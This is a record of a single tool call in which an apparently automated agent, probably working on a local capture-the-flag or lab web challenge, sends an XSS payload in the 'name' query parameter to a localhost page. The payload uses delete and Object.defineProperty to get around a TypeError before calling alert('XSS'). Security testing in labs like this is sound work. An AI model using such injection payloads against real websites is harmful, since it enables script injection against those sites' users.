# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success if alert('XSS') appears instead of TypeError; failure if same TypeError means delete doesn't affect non-configurable property","directly_call_identifier":"delete_this_name_before_defprop","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"XSS","method":"GET","query-params":"name=delete this.name; Object.defineProperty(this,'name',{value:1}); alert('XSS');//","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32801/page"}}
```

